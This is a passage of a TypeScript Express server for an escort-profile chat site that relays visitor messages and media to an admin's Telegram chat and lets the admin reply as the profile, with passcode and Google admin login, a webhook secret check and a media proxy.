        const normalized = await ensureTelegramCompatiblePhotoBuffer(rawBuf, detected, localPath);
        return normalized ? { ...normalized } : null;
      }
    } catch {
      // fall through to remote origin fetch if available
    }
  }

  // On serverless Vercel functions, static assets live on the CDN origin rather than lambda disk
  if (imageUrl.startsWith('/') && lastKnownOrigin) {
    const remoteAssetUrl = `${lastKnownOrigin}${imageUrl}`;
    return fetchRemotePhotoForTelegram(remoteAssetUrl);
  }

  return null;
}

async function sendTelegramPhoto(
  chatId: string,
  imageUrl: string,
  caption: string,
  options?: { replyToMessageId?: number; replyMarkup?: Record<string, unknown> }
): Promise<{ message_id?: number } | null> {
  const token = telegramConfig.botToken;
  if (!token || !chatId) return null;

  const resolved = await resolvePhotoForTelegram(imageUrl);
  if (!resolved) return null;

  try {
    if (resolved.fileId) {
      const res = await callTelegramApi<{ message_id: number; photo?: Array<{ file_id: string }> }>(
        token,
        'sendPhoto',
        {
          chat_id: chatId,
          photo: resolved.fileId,
          caption,
          parse_mode: 'HTML',
          reply_to_message_id: options?.replyToMessageId,
          ...(options?.replyMarkup ? { reply_markup: options.replyMarkup } : {}),
        }
      );
      if (res.ok && res.result) return { message_id: res.result.message_id };
      telegramFileIdCache.delete(imageUrl);
      const fresh = await resolvePhotoForTelegram(imageUrl);
      if (fresh?.buf) {
        resolved.fileId = undefined;
        resolved.buf = fresh.buf;
        resolved.mime = fresh.mime;
        resolved.filename = fresh.filename;
      } else if (fresh?.externalUrl) {
        resolved.fileId = undefined;
        resolved.externalUrl = fresh.externalUrl;
      } else {
        return null;
      }
    }

    if (resolved.buf) {
      const form = new FormData();
      form.append('chat_id', chatId);
      form.append('caption', caption);
      form.append('parse_mode', 'HTML');
      if (options?.replyToMessageId) {
        form.append('reply_to_message_id', String(options.replyToMessageId));
      }
      if (options?.replyMarkup) {
        form.append('reply_markup', JSON.stringify(options.replyMarkup));
      }
      form.append('photo', new Blob([new Uint8Array(resolved.buf)], { type: resolved.mime }), resolved.filename);
      const res = await fetch(`https://api.telegram.org/bot${token}/sendPhoto`, {
        method: 'POST',
        body: form,
        signal: AbortSignal.timeout(3500),
      });
      const json = (await res.json()) as {
        ok: boolean;
        result?: { message_id: number; photo?: Array<{ file_id: string }> };
        description?: string;
      };
      if (json.ok && json.result) {
        telegramLastError = null;
        const bestPhoto = json.result.photo?.[json.result.photo.length - 1];
        if (bestPhoto?.file_id) {
          telegramFileIdCache.set(imageUrl, bestPhoto.file_id);
        }
        return { message_id: json.result.message_id };
      }
      telegramLastError = json.description || 'Failed to upload photo to Telegram';
    }

    if (resolved.externalUrl) {
      const res = await callTelegramApi<{ message_id: number; photo?: Array<{ file_id: string }> }>(
        token,
        'sendPhoto',
        {
          chat_id: chatId,
          photo: resolved.externalUrl,
          caption,
          parse_mode: 'HTML',
          reply_to_message_id: options?.replyToMessageId,
          ...(options?.replyMarkup ? { reply_markup: options.replyMarkup } : {}),
        }
      );
      if (res.ok && res.result) {
        telegramLastError = null;
        const bestPhoto = res.result.photo?.[res.result.photo.length - 1];
        if (bestPhoto?.file_id) {
          telegramFileIdCache.set(imageUrl, bestPhoto.file_id);
        }
        return { message_id: res.result.message_id };
      }
      if (!res.ok) {
        telegramLastError = res.description || 'Failed to send photo URL to Telegram';
      }
    }
  } catch (err) {
    telegramLastError = err instanceof Error ? err.message : 'Telegram photo error';
  }
  return null;
}

async function sendTelegramPhotoFromCandidates(
  chatId: string,
  candidates: string[],
  caption: string,
  options?: { replyToMessageId?: number; replyMarkup?: Record<string, unknown> }
): Promise<{ message_id?: number } | null> {
  for (const candidate of candidates.slice(0, 2)) {
    if (!candidate) continue;
    const result = await sendTelegramPhoto(chatId, candidate, caption, options);
    if (result?.message_id) return result;
  }
  return null;
}

async function sendTelegramMediaGroupWithCaption(
  chatId: string,
  providerCandidates: string[],
  visitorImageUrl: string,
  caption: string
): Promise<number[] | null> {
  const token = telegramConfig.botToken;
  if (!token || !chatId) return null;

  let resolvedProvider: ResolvedTelegramPhoto | null = null;
  let chosenProviderUrl = '';
  for (const cand of providerCandidates.slice(0, 2)) {
    const res = await resolvePhotoForTelegram(cand);
    if (res && (res.fileId || res.buf || res.externalUrl)) {
      resolvedProvider = res;
      chosenProviderUrl = cand;
      break;
    }
  }
  if (!resolvedProvider) return null;

  const resolvedVisitor = await resolvePhotoForTelegram(visitorImageUrl);
  if (!resolvedVisitor) return null;

  try {
    const form = new FormData();
    form.append('chat_id', chatId);

    const mediaArray: Array<Record<string, unknown>> = [];
    const items = [
      { resolved: resolvedProvider, sourceUrl: chosenProviderUrl, withCaption: true },
      { resolved: resolvedVisitor, sourceUrl: visitorImageUrl, withCaption: false },
    ];

    items.forEach((item, idx) => {
      const entry: Record<string, unknown> = { type: 'photo' };
      if (item.resolved.fileId) {
        entry.media = item.resolved.fileId;
      } else if (item.resolved.externalUrl) {
        entry.media = item.resolved.externalUrl;
      } else if (item.resolved.buf) {
        const attachKey = `file${idx}`;
        entry.media = `attach://${attachKey}`;
        form.append(attachKey, new Blob([new Uint8Array(item.resolved.buf)], { type: item.resolved.mime }), item.resolved.filename);
      }
      if (item.withCaption) {
        entry.caption = caption;
        entry.parse_mode = 'HTML';
      }
      mediaArray.push(entry);
    });

    form.append('media', JSON.stringify(mediaArray));

    const res = await fetch(`https://api.telegram.org/bot${token}/sendMediaGroup`, {
      method: 'POST',
      body: form,
      signal: AbortSignal.timeout(8000),
    });
    const json = (await res.json()) as {
      ok: boolean;
      result?: Array<{ message_id: number; photo?: Array<{ file_id: string }> }>;
    };
    if (json.ok && Array.isArray(json.result) && json.result.length > 0) {
      const firstPhoto = json.result[0]?.photo;
      if (chosenProviderUrl && firstPhoto?.length) {
        telegramFileIdCache.set(chosenProviderUrl, firstPhoto[firstPhoto.length - 1].file_id);
      }
      return json.result.map((m) => m.message_id).filter(Boolean);
    }
  } catch {
    // fallback
  }
  return null;
}

async function sendTelegramVoiceOrAudio(
  chatId: string,
  audioUrl: string,
  caption: string,
  options?: { replyToMessageId?: number; replyMarkup?: Record<string, unknown> }
): Promise<{ message_id?: number } | null> {
  const token = telegramConfig.botToken;
  if (!token || !chatId || !audioUrl) return null;

  let rawBuf: Buffer | null = null;
  let mime = 'audio/mp4';

  if (audioUrl.startsWith('data:')) {
    const commaIdx = audioUrl.indexOf(',');
    if (commaIdx !== -1) {
      const meta = audioUrl.slice(5, commaIdx);
      const b64 = audioUrl.slice(commaIdx + 1);
      const mimePart = meta.replace(/;base64/i, '').split(';')[0].trim().toLowerCase();
      if (mimePart) mime = mimePart;
      try {
        rawBuf = Buffer.from(b64, 'base64');
      } catch {
        rawBuf = null;
      }
    }
  } else if (audioUrl.startsWith('/api/media/telegram/')) {
    const match = /^\/api\/media\/telegram\/([^?]+)/.exec(audioUrl);
    if (match?.[1]) {
      const cached = await fetchAndCacheTelegramFile(token, decodeURIComponent(match[1]), 'audio/ogg');
      if (cached) {
        rawBuf = cached.buf;
        mime = cached.contentType;
      }
    }
  }

  if (!rawBuf || rawBuf.length < 32) return null;

  const isOgg = mime.includes('ogg');
  const method = isOgg ? 'sendVoice' : 'sendAudio';
  const fieldName = isOgg ? 'voice' : 'audio';
  const ext = isOgg
    ? 'ogg'
    : mime.includes('wav')
    ? 'wav'
    : mime.includes('mpeg') || mime.includes('mp3')
    ? 'mp3'
    : mime.includes('webm')
    ? 'webm'
    : 'm4a';

  try {
    const form = new FormData();
    form.append('chat_id', chatId);
    form.append('caption', caption);
    form.append('parse_mode', 'HTML');
    if (options?.replyToMessageId) {
      form.append('reply_to_message_id', String(options.replyToMessageId));
    }
    if (options?.replyMarkup) {
      form.append('reply_markup', JSON.stringify(options.replyMarkup));
    }
    form.append(
      fieldName,
      new Blob([new Uint8Array(rawBuf)], { type: mime }),
      `voice_note.${ext}`
    );

    const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
      method: 'POST',
      body: form,
      signal: AbortSignal.timeout(6000),
    });
    const json = (await res.json()) as {
      ok: boolean;
      result?: { message_id: number };
      description?: string;
    };
    if (json.ok && json.result) {
      telegramLastError = null;
      return { message_id: json.result.message_id };
    }
    telegramLastError = json.description || `Telegram ${method} failed`;
  } catch (err) {
    telegramLastError = err instanceof Error ? err.message : 'Telegram audio error';
  }
  return null;
}

async function forwardVisitorMessageToTelegram(
  cid: string,
  vid: string,
  visitorLabel: string,
  profileId: string,
  msg: StoredMessage,
  fallbackMeta?: { providerName?: string; providerImage?: string }
): Promise<boolean> {
  if (!telegramConfig.enabled || !telegramConfig.forwardMessages) return false;
  if (!telegramConfig.botToken || !telegramConfig.adminChatId) {
    telegramLastError = !telegramConfig.botToken
      ? 'Telegram Bot Token missing on server container — add TELEGRAM_BOT_TOKEN in Vercel Environment Variables.'
      : 'Telegram Admin Chat ID missing — add TELEGRAM_ADMIN_CHAT_ID in Vercel Environment Variables.';
    return false;
  }

  ensureDataDir();

  const providerName = fallbackMeta?.providerName || getProviderName(profileId);
  const providerCandidates =
    profileId === 'customer-service'
      ? []
      : getProviderImageCandidates(profileId, fallbackMeta?.providerImage);
  const safeVisitor = escapeHtml(visitorLabel || `Visitor #${vid.slice(-4).toUpperCase()}`);
  const safeProvider = escapeHtml(providerName);
  const safeTime = escapeHtml(msg.timestamp || 'Just now');

  const buildBodyLine = (maxRawTextLen = 650) => {
    const rawOriginal = msg.originalText || msg.text || '';
    const hasTranslation = Boolean(
      msg.detectedLanguage &&
        msg.detectedLanguage !== 'en' &&
        msg.translatedTextEn &&
        msg.translatedTextEn.trim() &&
        msg.translatedTextEn.trim() !== rawOriginal.trim()
    );
    const displayEn = hasTranslation ? msg.translatedTextEn! : rawOriginal;
    const langLabel = escapeHtml(
      msg.detectedLanguageName || getLanguageDisplayName(msg.detectedLanguage)
    );

    const wasTruncated = displayEn.length > maxRawTextLen;
    const clippedEn = wasTruncated ? `${displayEn.slice(0, maxRawTextLen)}…` : displayEn;
    const clippedOrig =
      rawOriginal.length > Math.floor(maxRawTextLen * 0.7)
        ? `${rawOriginal.slice(0, Math.floor(maxRawTextLen * 0.7))}…`
        : rawOriginal;

    const textBlock = hasTranslation
      ? `🌐 <b>English (from ${langLabel}):</b>\n${escapeHtml(clippedEn)}\n\n📝 <i>Original (${langLabel}):</i> ${escapeHtml(clippedOrig)}`
      : escapeHtml(clippedEn || 'Sent a message');

    let bodyLine = '';
    if (msg.tapType) {
      const tapLabels: Record<string, string> = {
        flame: '🔥 Sent a Flame tap',
        devil: '😈 Sent a Looking tap',
        wave: '👋 Sent a Friendly Wave',
        water: '💧 Sent a Refresh tap',
        coffee: '☕ Sent a Meet/Coffee tap',
      };
      bodyLine = tapLabels[msg.tapType] || `⚡ Sent a ${escapeHtml(msg.tapType)} tap`;
    } else if (msg.isLocation) {
      bodyLine = `📍 Shared location: ${escapeHtml(msg.locationName || 'Nearby Location')}`;
    } else if (msg.isAudio) {
      bodyLine = `🎙️ Sent a voice note (${escapeHtml(msg.audioDuration || '0:05')})`;
    } else if (msg.imageUrl) {
      bodyLine = msg.isExpiring
        ? `🔥 Sent a View-Once photo (${msg.viewOnceSeconds || 10}s)`
        : `🖼️ Sent a photo`;
      if (rawOriginal) bodyLine += `\n${textBlock}`;
    } else if (msg.videoUrl) {
      bodyLine = `🎥 Sent a video clip`;
      if (rawOriginal) bodyLine += `\n${textBlock}`;
    } else {
      bodyLine = textBlock;
    }

    return { bodyLine, wasTruncated };
  };

  const formatEnvelope = (bodyLine: string) =>
    [
      `💬 <b>New Message → ${safeProvider}</b>`,
      `👤 <b>Visitor:</b> ${safeVisitor}`,
      `🕒 <b>Time:</b> ${safeTime}`,
      '',
      bodyLine,
      '',
      `↩️ <i>Swipe/Reply to this message in Telegram to reply as ${safeProvider}</i>`,
      `<code>ref:${escapeHtml(vid)}|${escapeHtml(profileId)}</code>`,
    ].join('\n');

  let { bodyLine, wasTruncated } = buildBodyLine(650);
  let captionText = formatEnvelope(bodyLine);
  if (captionText.length > 980) {
    ({ bodyLine, wasTruncated } = buildBodyLine(260));
    captionText = formatEnvelope(bodyLine);
  }
  if (captionText.length > 980) {
    wasTruncated = true;
    ({ bodyLine } = buildBodyLine(120));
    captionText = formatEnvelope(bodyLine);
  }
  if (captionText.length > 1000) {
    wasTruncated = true;
    ({ bodyLine } = buildBodyLine(48));
    captionText = formatEnvelope(bodyLine).slice(0, 1000);
  }

  const mapping: TelegramThreadMapping = {
    conversationId: cid,
    visitorId: vid,
    visitorLabel: visitorLabel || `Visitor #${vid.slice(-4).toUpperCase()}`,
    profileId,
    providerName,
    createdAt: Date.now(),
  };
  state.lastForwardedTelegramThread = mapping;
  saveState();

  let sentMessageIds: number[] = [];
  const replyMarkup = buildAlertInlineKeyboard();

  if (msg.imageUrl) {
    const groupIds =
      providerCandidates.length > 0
        ? await sendTelegramMediaGroupWithCaption(
            telegramConfig.adminChatId,
            providerCandidates,
            msg.imageUrl,
            captionText
          )
        : null;

    if (groupIds && groupIds.length > 0) {
      sentMessageIds = groupIds;
      const barRes = await sendTelegramText(
        telegramConfig.adminChatId,
        `⚡ <b>One-Tap Reply as ${safeProvider}</b> → ${safeVisitor}\n<code>ref:${escapeHtml(vid)}|${escapeHtml(profileId)}</code>`,
        { replyToMessageId: groupIds[0], replyMarkup }
      );
      if (barRes?.message_id) {
        sentMessageIds.push(barRes.message_id);
      }
    } else {
      const visitorPhotoRes = await sendTelegramPhoto(
        telegramConfig.adminChatId,
        msg.imageUrl,
        captionText,
        { replyMarkup }
      );
      if (visitorPhotoRes?.message_id) {
        sentMessageIds = [visitorPhotoRes.message_id];
        if (providerCandidates.length > 0) {
          const escortPicRes = await sendTelegramPhotoFromCandidates(
            telegramConfig.adminChatId,
            providerCandidates,
            `📸 <b>${safeProvider}</b> (escort profile)`,
            { replyToMessageId: visitorPhotoRes.message_id }
          );
          if (escortPicRes?.message_id) {
            sentMessageIds.push(escortPicRes.message_id);
          }
        }
      }
    }
  }

  if (msg.isAudio && msg.audioUrl) {
    const voiceRes = await sendTelegramVoiceOrAudio(
      telegramConfig.adminChatId,
      msg.audioUrl,
      captionText,
      { replyMarkup }
    );
    if (voiceRes?.message_id) {
      sentMessageIds = [voiceRes.message_id];
    }
  }

  // Always push the escort's photo alongside visitor chat messages (text, tap, location, video)
  if (sentMessageIds.length === 0 && providerCandidates.length > 0) {
    const escortPhotoRes = await sendTelegramPhotoFromCandidates(
      telegramConfig.adminChatId,
      providerCandidates,
      captionText,
      { replyMarkup }
    );
    if (escortPhotoRes?.message_id) {
      sentMessageIds = [escortPhotoRes.message_id];
    }
  }

  if (sentMessageIds.length === 0) {
    const bodyResult = buildBodyLine(1400);
    wasTruncated = wasTruncated || bodyResult.wasTruncated;
    let fullText = formatEnvelope(bodyResult.bodyLine);
    if (fullText.length > 3950) {
      const compactResult = buildBodyLine(900);
      wasTruncated = true;
      fullText = formatEnvelope(compactResult.bodyLine);
    }
    const textRes =
      (await sendTelegramText(telegramConfig.adminChatId, fullText, { replyMarkup })) ||
      (await sendTelegramText(telegramConfig.adminChatId, fullText));
    if (textRes?.message_id) {
      sentMessageIds = [textRes.message_id];
    }
  }

  if (sentMessageIds.length > 0 && wasTruncated && msg.text) {
    const overflowRes = await sendTelegramText(
      telegramConfig.adminChatId,
      `📄 <b>Full message from ${safeVisitor}:</b>\n${escapeHtml(msg.text.slice(0, 3500))}`,
      { replyToMessageId: sentMessageIds[0] }
    );
    if (overflowRes?.message_id) {
      sentMessageIds.push(overflowRes.message_id);
    }
  }

  for (const tgMsgId of sentMessageIds) {
    recordTelegramMapping(tgMsgId, mapping);
  }
  if (sentMessageIds.length > 0 && msg.id) {
    const prevIds = Array.isArray(state.telegramForwardedMessageIds)
      ? state.telegramForwardedMessageIds
      : [];
    if (!prevIds.includes(msg.id)) {
      state.telegramForwardedMessageIds = [...prevIds, msg.id].slice(-500);
      saveState();
    }
    return true;
  }
  return false;
}

const app = express();
app.set('trust proxy', 1);
app.use(express.json({ limit: '25mb' }));
app.use((req, _res, next) => {
  state = loadState();
  telegramConfig = loadTelegramConfig();
  const hook = buildWebhookUrlFromRequest(req);
  if (hook) {
    lastKnownOrigin = hook.replace(/\/api\/telegram\/webhook$/, '');
  }
  next();
});

app.get('/api/health', async (_req, res) => {
  await hydrateSharedState(4000);
  const storageBackend = getStorageBackend();
  res.json({
    ok: true,
    runtime: 'vercel-serverless',
    storageBackend,
    sharedStorageConfigured: storageBackend !== 'ephemeral-tmp',
    telegramReady: Boolean(telegramConfig.enabled && telegramConfig.botToken),
  });
});

app.get('/api/admin/auth/status', async (req, res) => {
  await hydrateSharedState(2000);
  res.json({
    configured: isAdminPasscodeConfigured(),
    authenticated: await isAdminRequestAsync(req),
  });
});

app.post('/api/admin/auth/google', async (req, res) => {
  await hydrateSharedState(1500);
  const idToken = typeof req.body?.idToken === 'string' ? req.body.idToken : '';
  const verified = await verifyFirebaseAdminIdToken(idToken);
  if (!verified.ok) {
    res.status(401).json({
      error: `Google account is not authorized for Admin access (${ADMIN_GOOGLE_EMAIL} required).`,
    });
    return;
  }
  const token = signAdminToken();
  res.json({ ok: true, token, email: verified.email });
});

app.post('/api/admin/auth/setup', async (req, res) => {
  await hydrateSharedState();
  if (isAdminPasscodeConfigured()) {
    res.status(409).json({ error: 'Admin passcode is already configured.' });
    return;
  }
  const passcode = typeof req.body?.passcode === 'string' ? req.body.passcode : '';
  if (passcode.trim().length < 8 || passcode.length > 128) {
    res.status(400).json({ error: 'Passcode must be between 8 and 128 characters.' });
    return;
  }
  state.adminPasscodeHash = hashPasscode(passcode);
  if (!state.adminTokenSecret) {
    state.adminTokenSecret = crypto.randomBytes(32).toString('hex');
  }
  saveState();
  await persistSharedState();
  const token = signAdminToken();
  res.json({ ok: true, token });
});

app.post('/api/admin/auth/login', async (req, res) => {
  await hydrateSharedState();
  if (!isAdminPasscodeConfigured()) {
    res.status(409).json({ error: 'Admin passcode is not configured yet.', needsSetup: true });
    return;
  }
  const passcode = typeof req.body?.passcode === 'string' ? req.body.passcode : '';
  if (!verifyAdminPasscode(passcode)) {
    res.status(401).json({ error: 'Invalid passcode.' });
    return;
  }
  const token = signAdminToken();
  res.json({ ok: true, token });
});

app.post('/api/admin/auth/change-passcode', requireAdminAuth, async (req, res) => {
  await hydrateSharedState();
  const currentPasscode =
    typeof req.body?.currentPasscode === 'string' ? req.body.currentPasscode : '';
  const newPasscode = typeof req.body?.newPasscode === 'string' ? req.body.newPasscode : '';
  if (!verifyAdminPasscode(currentPasscode)) {
    res.status(401).json({ error: 'Current passcode is incorrect.' });
    return;
  }
  if (newPasscode.trim().length < 8 || newPasscode.length > 128) {
    res.status(400).json({ error: 'New passcode must be between 8 and 128 characters.' });
    return;
  }
  state.adminPasscodeHash = hashPasscode(newPasscode);
  saveState();
  await persistSharedState();
  const token = signAdminToken();
  res.json({ ok: true, token });
});

app.post('/api/admin/auth/logout', (_req, res) => {
  res.json({ ok: true });
});

app.post('/api/telegram/webhook', async (req, res) => {
  try {
    await hydrateSharedState();
    const expectedSecret = getTelegramWebhookSecret();
    if (expectedSecret) {
      const receivedSecret = (req.header('x-telegram-bot-api-secret-token') || '').trim();
      const a = Buffer.from(receivedSecret, 'utf-8');
      const b = Buffer.from(expectedSecret, 'utf-8');
      if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) {
        res.status(401).json({ error: 'Unauthorized webhook token' });
        return;
      }
    }
    const hookUrl = buildWebhookUrlFromRequest(req);
    if (hookUrl) {
      lastRegisteredWebhookUrl = hookUrl;
      lastWebhookVerifiedAt = Date.now();
    }
    await processTelegramUpdate((req.body || {}) as TelegramUpdate);
    await persistSharedState({ skipRemoteRefetchIfRecentMs: 1500 });
  } catch (err) {
    telegramLastError = err instanceof Error ? err.message : 'Webhook update error';
  }
  res.json({ ok: true });
});

app.get('/api/media/telegram/:fileId', async (req, res) => {
  const rawFileId = String(req.params.fileId || '');
  if (!/^[a-zA-Z0-9_\-]{6,200}$/.test(rawFileId)) {
    res.status(400).send('Invalid media ID');
    return;
  }
  if (!telegramConfig.botToken) {
    res.status(503).send('Telegram bot not configured');
    return;
  }
  const allowedMimes = new Set([
    'image/jpeg',
    'image/png',
    'image/webp',
    'image/gif',
    'video/mp4',
    'audio/ogg',
    'audio/mpeg',
    'audio/mp4',
    'audio/wav',
    'audio/webm',
  ]);
  const requestedMime = typeof req.query.mime === 'string' ? req.query.mime : 'image/jpeg';
  const fallbackMime = allowedMimes.has(requestedMime) ? requestedMime : 'image/jpeg';

  try {
    const fileRes = await callTelegramApi<{ file_path?: string }>(
      telegramConfig.botToken,
      'getFile',
      { file_id: rawFileId }
    );
    const filePath = fileRes.result?.file_path;
    if (!fileRes.ok || !isSafeTelegramFilePath(filePath)) {
      res.status(404).send('Media unavailable');
      return;
    }

    const dl = await fetch(`https://api.telegram.org/file/bot${telegramConfig.botToken}/${filePath}`, {
      redirect: 'manual',
      signal: AbortSignal.timeout(8000),
    });
    if (!dl.ok) {
      res.status(404).send('Media download failed');
      return;
    }
    const contentLen = Number(dl.headers.get('content-length') || 0);
    if (contentLen > 15 * 1024 * 1024) {
      res.status(413).send('Media file too large');
      return;
    }
    const arrayBuf = await dl.arrayBuffer();
    if (arrayBuf.byteLength > 15 * 1024 * 1024) {
      res.status(413).send('Media file too large');
      return;
    }
    const rawHeaderMime = (dl.headers.get('content-type') || '').split(';')[0].trim();
    let contentType =
      rawHeaderMime && rawHeaderMime !== 'application/octet-stream' ? rawHeaderMime : fallbackMime;
    if (filePath.endsWith('.png')) contentType = 'image/png';
    else if (filePath.endsWith('.webp')) contentType = 'image/webp';
    else if (filePath.endsWith('.gif')) contentType = 'image/gif';
    else if (filePath.endsWith('.jpg') || filePath.endsWith('.jpeg')) contentType = 'image/jpeg';
    else if (filePath.endsWith('.mp4')) contentType = 'video/mp4';
    else if (filePath.endsWith('.m4a')) contentType = 'audio/mp4';
    else if (filePath.endsWith('.mp3')) contentType = 'audio/mpeg';
    else if (filePath.endsWith('.wav')) contentType = 'audio/wav';
    else if (filePath.endsWith('.ogg') || filePath.endsWith('.oga')) contentType = 'audio/ogg';

    const buf = Buffer.from(arrayBuf);
    res.setHeader('Content-Type', contentType);
    res.setHeader('Accept-Ranges', 'bytes');
    res.setHeader('Cache-Control', 'public, max-age=31536000, immutable');

    const rangeHeader = req.headers.range;
    if (typeof rangeHeader === 'string' && rangeHeader.startsWith('bytes=')) {
      const total = buf.length;
      const parts = rangeHeader.replace(/^bytes=/, '').split('-');
      const start = parts[0] ? Number.parseInt(parts[0], 10) : 0;
      const end = parts[1] ? Math.min(total - 1, Number.parseInt(parts[1], 10)) : total - 1;
      if (Number.isFinite(start) && Number.isFinite(end) && start >= 0 && start <= end && start < total) {
        const chunk = buf.subarray(start, end + 1);
        res.status(206);
        res.setHeader('Content-Range', `bytes ${start}-${end}/${total}`);
        res.setHeader('Content-Length', chunk.length);
        res.send(chunk);
        return;
      }
    }

    res.setHeader('Content-Length', buf.length);
    res.send(buf);
  } catch {
    res.status(500).send('Media proxy error');
  }
});

app.get('/api/chat/state', async (req, res) => {
  res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate');
  const isAdminQuery = req.query.admin === 'true';
  const isRealtime = req.query.realtime === '1';
  await hydrateSharedState(isRealtime ? 150 : isAdminQuery ? 250 : 2500);
  if (isAdminQuery && !(await isAdminRequestAsync(req))) {
    res.status(401).json({ error: 'Unauthorized: admin authentication required' });
    return;
  }
  await ensureVercelTelegramWebhook(req, { maxAgeMs: 300_000 });
  const visitorId = typeof req.query.visitorId === 'string' ? req.query.visitorId : '';

  if (isAdminQuery) {
    const {
      telegramMessageMap: _ignoredMap,
      telegramConfig: _ignoredConfig,
      adminPasscodeHash: _ignoredHash,
      adminTokenSecret: _ignoredSecret,
      ...adminSafeState
    } = state;
    const sanitizedSignIns = (adminSafeState.signInRecords || []).map((rec) => {
      if (!rec || typeof rec !== 'object') return rec;
      const { password: _pw, ...rest } = rec as Record<string, unknown>;
      return rest;
    });
    res.json({ ...adminSafeState, signInRecords: sanitizedSignIns });
    return;
  }

  const visitorTag = visitorId ? visitorId.slice(-4).toUpperCase() : '';
  const syntheticTagId = visitorTag ? `vis_tag_${visitorTag}` : '';
  const visitorConversations: Record<string, StoredConversation> = {};

  if (visitorId) {
    const vIdLower = visitorId.toLowerCase();
    for (const conv of Object.values(state.conversations)) {
      const convVid = (conv.visitorId || '').toLowerCase();
      const matches =
        convVid === vIdLower ||
        (syntheticTagId && convVid === syntheticTagId.toLowerCase());

      if (matches) {
        const existing = visitorConversations[conv.profileId];
        let finalizedConv: StoredConversation;
        if (existing) {
          const deletedIds = new Set<string>([
            ...(existing.deletedMessageIds || []),
            ...(conv.deletedMessageIds || []),
          ]);
          const msgMap = new Map<string, StoredMessage>();
          for (const m of existing.messages || []) {
            if (m?.id && !deletedIds.has(m.id)) msgMap.set(m.id, m);
          }
          for (const m of conv.messages || []) {
            if (!m?.id || deletedIds.has(m.id)) continue;
            const prev = msgMap.get(m.id);
            if (!prev || (m.editedAt || 0) >= (prev.editedAt || 0)) {
              msgMap.set(m.id, m);
            }
          }
          const mergedMsgs = Array.from(msgMap.values()).sort(
            (a, b) => (a.createdAt || 0) - (b.createdAt || 0)
          );
          finalizedConv = {
            ...existing,
            ...conv,
            visitorId,
            conversationId: makeConversationId(visitorId, conv.profileId),
            deletedMessageIds: Array.from(deletedIds).slice(-50),
            messages: mergedMsgs,
            lastMessage: mergedMsgs[mergedMsgs.length - 1] || {
              id: '0',
              senderId: 'me',
              text: '',
              timestamp: '',
              read: true,
            },
            unreadCount: Math.max(existing.unreadCount || 0, conv.unreadCount || 0),
          };
        } else {
          finalizedConv = {
            ...conv,
            visitorId,
            conversationId:
              conv.visitorId === visitorId
                ? conv.conversationId
                : makeConversationId(visitorId, conv.profileId),
          };
        }
        visitorConversations[conv.profileId] = finalizedConv;
        visitorConversations[finalizedConv.conversationId] = finalizedConv;
      }
    }
  }

  res.json({
    conversations: visitorConversations,
    signInRecords: [],
    reports: [],
    providerStatuses: state.providerStatuses,
    profiles: state.profiles,
    deletedProfileIds: state.deletedProfileIds || [],
    profileReviews: state.profileReviews || {},
  });
});

app.get('/api/chat/events', (_req, res) => {
  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.write('retry: 30000\n');
  res.write(`data: ${JSON.stringify({ type: 'CONNECTED', timestamp: Date.now() })}\n\n`);
  res.end();
});

app.post('/api/chat/message', async (req, res) => {
  const {
    profileId,
    visitorId,
    visitorLabel,
    visitorLanguage,
    visitorLanguageName,
    conversationId,
    senderRole,
    message,
    providerName,
    providerImage,
  } = req.body || {};
  if (!profileId || !message || !message.id) {
    res.status(400).json({ error: 'profileId and message are required' });
    return;
  }

  const resolvedRoleCheck = senderRole || (message.senderId === 'me' ? 'visitor' : 'escort');
  if (resolvedRoleCheck === 'escort' || (message.senderId && message.senderId !== 'me')) {
    if (!isAdminRequest(req)) {
      res.status(401).json({ error: 'Unauthorized: admin authentication required' });
      return;
    }
  }

  await hydrateSharedState();

  const vid = sanitizeIdPart(visitorId || 'visitor_default', 'visitor_default');
  const cid = conversationId || makeConversationId(vid, profileId);
  const label = visitorLabel || `Visitor #${vid.slice(-4).toUpperCase()}`;

  const existing: StoredConversation = state.conversations[cid] || {
    conversationId: cid,
    visitorId: vid,
    visitorLabel: label,
    profileId,
    unreadCount: 0,
    adminUnreadCount: 0,
    leadStage: 'inquiry',
    adminNotes: '',
    updatedAt: Date.now(),
    lastMessage: message,
    messages: [],
  };

  if (visitorLabel) existing.visitorLabel = visitorLabel;
  const bodyLangNorm = normalizeLangCode(visitorLanguage);
  if (bodyLangNorm && bodyLangNorm !== 'en') {
    existing.visitorLanguage = bodyLangNorm;
    existing.visitorLanguageName = getLanguageDisplayName(bodyLangNorm, visitorLanguageName);
  }

  let savedMessage: StoredMessage | undefined;

  if (!existing.messages.some((m) => m.id === message.id)) {
    const resolvedRole = senderRole || (message.senderId === 'me' ? 'visitor' : 'escort');
    const rawText = typeof message.text === 'string' ? message.text.slice(0, 4000) : undefined;
    let storedMsg: StoredMessage = {
      ...message,
      text: rawText,
      visitorId: vid,
      createdAt: typeof message.createdAt === 'number' ? message.createdAt : Date.now(),
      readByAdmin: resolvedRole === 'escort',
    };

    if (resolvedRole !== 'escort' && rawText && rawText.trim() && !message.tapType && !message.isLocation) {
      const hintLang = bodyLangNorm || existing.visitorLanguage;
      const detected = await detectAndTranslateToEnglish(rawText, hintLang);
      if (!detected.isEnglish && detected.languageCode !== 'en') {
        existing.visitorLanguage = detected.languageCode;
        existing.visitorLanguageName = detected.languageName;
        storedMsg = {
          ...storedMsg,
          originalText: rawText,
          detectedLanguage: detected.languageCode,
          detectedLanguageName: detected.languageName,
          translatedTextEn: detected.englishText,
        };
      }
    } else if (
      resolvedRole === 'escort' &&
      rawText &&
      rawText.trim() &&
      !message.tapType &&
      !message.isLocation &&
      !message.isAudio
    ) {
      const targetLang = resolveConversationVisitorLanguage(cid);
      if (targetLang && targetLang.code !== 'en' && !message.translatedLang) {
        const localized = await translateFromEnglishToLanguage(
          rawText,
          targetLang.code,
          targetLang.name
        );
        if (localized.translated && localized.text !== rawText) {
          storedMsg = {
            ...storedMsg,
            text: localized.text,
            originalText: rawText,
            translatedTextEn: rawText,
            detectedLanguage: 'en',
            detectedLanguageName: 'English',
            translatedLang: localized.languageCode,
            translatedLangName: localized.languageName,
          };
        }
      }
    }

    savedMessage = storedMsg;
    existing.messages.push(storedMsg);
    existing.lastMessage = storedMsg;
    existing.updatedAt = Date.now();
    if (resolvedRole === 'escort') {
      existing.unreadCount = (existing.unreadCount || 0) + 1;
    } else {
